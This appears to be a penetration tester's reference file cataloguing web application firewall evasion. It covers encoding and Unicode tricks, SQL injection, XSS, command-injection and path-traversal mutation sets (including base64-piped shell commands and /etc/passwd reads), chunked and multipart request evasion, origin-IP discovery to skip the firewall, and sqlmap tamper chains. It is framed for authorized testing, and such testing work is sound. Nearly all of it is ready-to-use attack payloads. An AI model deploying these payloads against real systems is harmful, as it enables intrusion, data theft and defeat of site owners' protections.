# WAF Bypass Payload Arsenal — `godmode-waf-bypass`

Cross-surface evasion payload sets: per-byte encodings, Unicode normalization candidates, per-context (SQLi/XSS/RCE/LFI) mutation sets, body-size padding, multipart and content-type variants, path normalization, and sqlmap tamper chains. Ladders and fixes are in [bypasses.md](bypasses.md). **A mutation that passes the WAF but doesn't execute at the sink is useless — always confirm the context.** Authorized scope; benign markers only. `SKILL.md` carries the curated subset + methodology.

---

## 1. Byte / character encodings (WAF↔app decode-depth gap)

```text
char   URL     double-URL   unicode      HTML-ent   overlong-UTF8   full-width
'      %27     %2527        \u0027       &#x27;     %c0%a7          (n/a)
"      %22     %2522        \u0022       &#x22;     %c0%a2
<      %3c     %253c        \u003c       &#x3c;     %c0%bc          ＜ (U+FF1C)
>      %3e     %253e        \u003e       &#x3e;     %c0%be          ＞ (U+FF1E)
(      %28     %2528        \u0028       &#x28;
)      %29     %2529        \u0029       &#x29;
space  %20 +   %2520        %u0020       &#x20;     %09 %0a %0b %0c %0d %a0
/      %2f     %252f        \u002f                  %c0%af
\      %5c     %255c        \u005c
.      %2e     %252e                                %c0%ae
null   %00     %2500                                (truncation / parser confusion)
```
Mix depths per tier: `%2527` if the proxy decodes once and the app twice; single `%27` if the reverse.
IIS-only `%uXXXX` form: `%u003c`, `%uff1c`. Overlong UTF-8 (`%c0%bc`) is rejected by modern decoders; it only
matters on legacy or custom decoders, so treat a hit as a finding about that decoder.

### 1b. Unicode normalization candidates (NFKC to ASCII)

```text
target  fullwidth   other compatibility forms (verify with recollapse -nt)
<       ＜ U+FF1C    ﹤ U+FE64
>       ＞ U+FF1E    ﹥ U+FE65
'       ＇ U+FF07
"       ＂ U+FF02    (also a Windows best-fit target)
/       ／ U+FF0F
.       ．U+FF0E
a-z     ａ-ｚ U+FF41-FF5A   ⓐ-ⓩ U+24D0-24E9
digits  ０-９ U+FF10-FF19   ① ... (NFKC → digits)
```
Generate per-position variants: `recollapse -m 3 -e 1 "<payload>"` and feed them to Intruder.

## 2. SQLi context (pair with `godmode-sqli`)

```sql
-- whitespace alternatives
'/**/OR/**/1=1-- -   'OR(1)=(1)-- -   '%0aOR%0a1=1-- -   '%a0OR%a01=1-- -
-- comment splitting + versioned (MySQL)
'UN/**/ION SE/**/LECT 1-- -   '/*!50000UNION*//*!50000SELECT*/1-- -
-- keyword-strip resilience
'UNIOUNIONN SELSELECTECT 1-- -
-- operator equivalents (= blocked)
' OR 1 LIKE 1-- -   ' OR 1 REGEXP 1-- -   ' OR 1 IN (1)-- -   ' OR 1 BETWEEN 0 AND 2-- -
-- string building
CHAR(97,100,109,105,110)   0x61646d696e   CHR(97)||CHR(100)   'ad'||'min'
-- JSON in SQL (Team82 2022): canonical expressions in bypasses.md section 5
-- MySQL scientific notation (GoSecure 2021): sqlmap --tamper=scientific
' AND ORD 1.e(MID((CURRENT_USER 1.e( 1.e) 1.e) 1.e,7 1.e,1 1.e) 1.e)>1-- -
```

## 3. XSS context (pair with `godmode-xss`)

```html
<!-- tag/attr case + split -->
<ScRiPt>alert(1)</ScRiPt>   <img src=x onerror=alert(1)>
<scr%00ipt>  <scr\nipt>      <!-- only where a server-side filter strips the NUL/newline before output; browsers do not -->
<!-- event handlers that dodge "script" signatures -->
<svg/onload=alert(1)>   <body onpageshow=alert(1)>   <details open ontoggle=alert(1)>
<!-- no-parentheses / no-alert forms -->
<svg onload=alert`1`>   <img src onerror=window['al'+'ert'](1)>   <a href=javascript:alert(1)>
<!-- HTML entity / unicode in JS context -->
&#x61;lert(1)   \u0061lert(1)   eval(atob('YWxlcnQoMSk='))
```

## 4. RCE / command context (pair with `godmode-rce`)

```bash
# separators + quoting to break token signatures
c'a't /etc/hostname  ca$@t /etc/hostname  /bin/c?t /etc/hostname  {cat,/etc/hostname}
w`echo h`oami         $(printf 'id')       i$@d                    ls${IFS}-la
# encoding the whole command
echo aWQ=|base64 -d|sh      $(echo -e '\x69\x64')
```

## 5. LFI / path traversal context

```text
..%2f..%2f..%2fetc%2fpasswd     ..%252f (double)     ....//....//etc/passwd (strip-resilient)
/;/admin   /foo/..;/admin   /admin;x=1        # Tomcat path parameters (Orange Tsai 2018)
/%2561dmin   //admin   /admin/.   /ADMIN (IIS)   # path-rule normalization gaps (bypasses.md section 8)
%c0%ae%c0%ae/                   ..%c0%af              ..\ (windows)        /etc/passwd%00
php://filter/convert.base64-encode/resource=index.php
```

## 6. Protocol / transport layer

```http
# chunked transfer-encoding — split the signature across chunks
POST /search HTTP/1.1
Host: t.example
Transfer-Encoding: chunked

3
q=U
4
NION
7
 SELECT
0

```
```text
HTTP/2 body-timing desync : WAF decides before body arrives (godmode-request-smuggling)
request-size padding      : {"pad":"A"*N,"q":"<payload>"} with N stepping 8K,16K,64K,128K,1M (bypasses.md section 1)
content-type flip         : send a form param as JSON (or vice-versa) when the WAF models only one
parameter pollution       : ?q=UNI&q=ON+SELECT (ASP.NET comma-join) ; array stacks (godmode-parameter-pollution)
multipart edge cases      : duplicate Content-Disposition name ; boundary confusion (WAFFLED)
duplicate Content-Type    : two Content-Type headers, app uses the last (CVE-2023-38199 class)
method override           : X-HTTP-Method-Override: PUT ; _method=PUT ; HEAD for GET
```

### 6b. Body padding generator

```bash
python3 -c "import json;print(json.dumps({'pad':'A'*131072,'q':\"' OR 1=1-- -\"}))" > padded.json
curl -s -o /dev/null -w '%{http_code}\n' -H 'Content-Type: application/json' --data-binary @padded.json https://t.example/api
```

### 6c. Multipart variants (benign value first, then the payload in the copy the app reads)

```http
Content-Type: multipart/form-data; boundary=AAA; boundary=BBB

--AAA
Content-Disposition: form-data; name="q"

benign
--AAA--
--BBB
Content-Disposition: form-data; name="q"

<payload>
--BBB--
```
```text
Content-Disposition: form-data; name="q"; name="safe"
Content-Disposition: form-data; name="f"; filename="a.png"; filename*=UTF-8''a%2Ephp
Content-Transfer-Encoding: base64          (per part; CVE-2022-39956 class)
```

## 7. TLS / client fingerprint (recognise it, coordinate with the program)

```text
Signs you are being filtered on client fingerprint, not payload: a challenge page or bot score on benign requests,
blocks that do not change with the payload, Cloudflare cf-mitigated: challenge.
Next step: ask the program for an allow-listed test identity or header, or drive the test from Burp's browser.
JA4+ reference (FoxIO): JA4 (TLS client), JA4H (HTTP client), JA4T (TCP).
```

## 8. Origin-IP discovery (skip the WAF entirely — confirm scope first)

```bash
# passive: crt.sh, SecurityTrails, Censys/Shodan 'ssl.cert.subject.CN', old DNS, MX records
# favicon hash, dev/staging subdomains off the CDN, SSRF/verbose-error IP leaks
# probe exempted paths too: /.well-known/acme-challenge/ (Cloudflare 2026 bypass class)
curl -s --resolve t.example:443:<origin-ip> -H 'Host: t.example' https://t.example/vuln?x=payload
# tools: cloudflair, unwaf, hakoriginfinder (authorized scope only)
```

## 9. sqlmap tamper chains (canonical list: bypasses.md section 11)

```bash
sqlmap -r req.txt --list-tampers
sqlmap -r req.txt --tamper=space2comment,between,randomcase,charencode --random-agent
sqlmap -r req.txt --dbms=mysql --tamper=scientific        # AWS WAF-era MySQL scientific-notation gap
```

## 10. Verification loop

```text
1. baseline: clean payload BLOCKED (403/406) ; benign request ALLOWED (200)
2. binary-search the blocked payload -> isolate the exact signature token/byte
3. apply the smallest mutation that clears the token (sections 1-6)
4. CONFIRM it still executes at the sink (reflect alert(document.domain) / version()/ id)
5. record the exact working mutation (both the bypass and the underlying vuln are the finding)
```
